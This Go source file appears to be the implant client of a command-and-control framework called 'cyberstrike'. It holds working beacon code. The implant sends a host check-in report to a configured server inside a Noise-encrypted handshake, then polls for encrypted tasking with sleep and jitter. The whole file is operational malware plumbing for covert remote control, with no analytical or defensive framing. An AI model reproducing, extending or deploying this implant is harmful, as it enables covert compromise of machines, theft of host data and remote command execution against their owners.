package main

import (
	"bytes"
	"context"
	"errors"
	"fmt"
	"io"
	"net/http"
	"strings"
	"time"

	"github.com/flynn/noise"
	"google.golang.org/protobuf/proto"

	pb "github.com/cyberstrike/cyberstrike/gen/go/cyberstrike/v1"
	"github.com/cyberstrike/cyberstrike/internal/noisechan"
	"github.com/cyberstrike/cyberstrike/internal/provision"
	"github.com/cyberstrike/cyberstrike/internal/wire"
)

var errTransportLost = errors.New("implant: transport lost")

type implantClient struct {
	cfg        provision.ImplantConfig
	http       *http.Client
	static     noise.DHKey
	peerStatic []byte

	send        *noise.CipherState
	recv        *noise.CipherState
	sessionID   string
	transportID string
	sendSeq     uint64
	lastRecvSeq uint64
	sleepSec    uint32
	jitterPct   uint32
}

func newImplantClient(cfg provision.ImplantConfig) (*implantClient, error) {
	static, err := cfg.StaticKey()
	if err != nil {
		return nil, err
	}
	peer, err := cfg.PeerStatic()
	if err != nil {
		return nil, err
	}
	if static.Public == nil || len(static.Public) != 32 {
		return nil, errors.New("implant: derived static public key is invalid")
	}
	return &implantClient{
		cfg: cfg, http: &http.Client{Timeout: 20 * time.Second},
		static: static, peerStatic: peer,
		sleepSec: cfg.SleepSec, jitterPct: cfg.JitterPct,
	}, nil
}

func (c *implantClient) resetTransport() {
	c.send, c.recv = nil, nil
	c.sessionID, c.transportID = "", ""
	c.sendSeq, c.lastRecvSeq = 0, 0
}

func (c *implantClient) endpoint(path string) string {
	return strings.TrimRight(c.cfg.ServerURL, "/") + path
}

func (c *implantClient) post(ctx context.Context, path string, body []byte, header map[string]string) ([]byte, int, error) {
	req, err := http.NewRequestWithContext(ctx, http.MethodPost, c.endpoint(path), bytes.NewReader(body))
	if err != nil {
		return nil, 0, err
	}
	req.Header.Set("Content-Type", "application/x-protobuf")
	for k, v := range header {
		req.Header.Set(k, v)
	}
	resp, err := c.http.Do(req)
	if err != nil {
		return nil, 0, err
	}
	defer resp.Body.Close()
	data, err := io.ReadAll(io.LimitReader(resp.Body, 8<<20))
	if err != nil {
		return nil, resp.StatusCode, err
	}
	return data, resp.StatusCode, nil
}

func (c *implantClient) handshake(ctx context.Context) error {
	report := collectCheckin(c.cfg)
	reportBytes, err := proto.Marshal(report)
	if err != nil {
		return fmt.Errorf("implant: marshal checkin: %w", err)
	}
	hs, err := noisechan.NewInitiator(c.static, c.peerStatic)
	if err != nil {
		return err
	}
	msg1, _, _, err := hs.WriteMessage(nil, reportBytes)
	if err != nil {
		return fmt.Errorf("implant: write handshake: %w", err)
	}
	reqBytes, err := proto.Marshal(&pb.HandshakeMessage{NoiseMessage: msg1, KeyEpoch: 1})
	if err != nil {
		return err
	}
	data, status, err := c.post(ctx, "/v1/handshake", reqBytes, nil)
	if err != nil {
		return fmt.Errorf("implant: handshake post: %w", err)
	}
	if status != http.StatusOK {
		return fmt.Errorf("implant: handshake rejected: status %d: %s", status, snippet(data))
	}
	var hsResp pb.HandshakeMessage
	if err := proto.Unmarshal(data, &hsResp); err != nil {
		return fmt.Errorf("implant: unmarshal handshake response: %w", err)
	}
	ackBytes, sendCS, recvCS, err := hs.ReadMessage(nil, hsResp.GetNoiseMessage())
	if err != nil || sendCS == nil || recvCS == nil {
		return fmt.Errorf("implant: finish handshake: %w", err)
	}
	var ack pb.CheckinAck
	if err := proto.Unmarshal(ackBytes, &ack); err != nil {
		return fmt.Errorf("implant: unmarshal ack: %w", err)
	}
	if ack.GetSessionId() == "" || ack.GetTransportId() == "" {
		return errors.New("implant: checkin ack missing session or transport id")
	}
	c.send, c.recv = sendCS, recvCS
	c.sessionID, c.transportID = ack.GetSessionId(), ack.GetTransportId()
	c.sendSeq, c.lastRecvSeq = 0, 0
	if ack.GetSleepSec() > 0 {
		c.sleepSec = ack.GetSleepSec()
	}
	if ack.GetJitterPct() > 0 {
		c.jitterPct = ack.GetJitterPct()
	}
	return nil
}

func (c *implantClient) poll(ctx context.Context, bundle *pb.FrameBundle) (*pb.FrameBundle, error) {
	if c.send == nil || c.recv == nil || c.transportID == "" {
		return nil, errTransportLost
	}
	plain, err := wire.EncodeFrameBundle(bundle)
	if err != nil {
		return nil, err
	}
	c.sendSeq++
	ct, err := noisechan.Seal(c.send, c.sendSeq, plain)
	if err != nil {
		return nil, err
	}
	reqBytes, err := proto.Marshal(&pb.SealedEnvelope{KeyEpoch: 1, Sequence: c.sendSeq, Ciphertext: ct})
	if err != nil {
		return nil, err
	}
	data, status, err := c.post(ctx, "/v1/poll", reqBytes, map[string]string{"X-CS-Transport": c.transportID})
	if err != nil {
		return nil, fmt.Errorf("implant: poll post: %w", err)
	}
	if status == http.StatusUnauthorized || status == http.StatusNotFound || status == http.StatusConflict {
		return nil, errTransportLost
	}
	if status != http.StatusOK {
		return nil, fmt.Errorf("implant: poll rejected: status %d: %s", status, snippet(data))
	}
	var env pb.SealedEnvelope
	if err := proto.Unmarshal(data, &env); err != nil {
		return nil, fmt.Errorf("implant: unmarshal poll envelope: %w", err)
	}
	if env.GetSequence() <= c.lastRecvSeq {
		return nil, errors.New("implant: replayed poll response")
	}
	respPlain, err := noisechan.Open(c.recv, env.GetSequence(), env.GetCiphertext())
	if err != nil {
		return nil, err
	}
	c.lastRecvSeq = env.GetSequence()
	resp, err := wire.DecodeFrameBundle(respPlain)
	if err != nil {
		return nil, err
	}
	return resp, nil
}

func snippet(b []byte) string {
	if len(b) > 200 {
		b = b[:200]
	}
	return strings.TrimSpace(string(b))
}
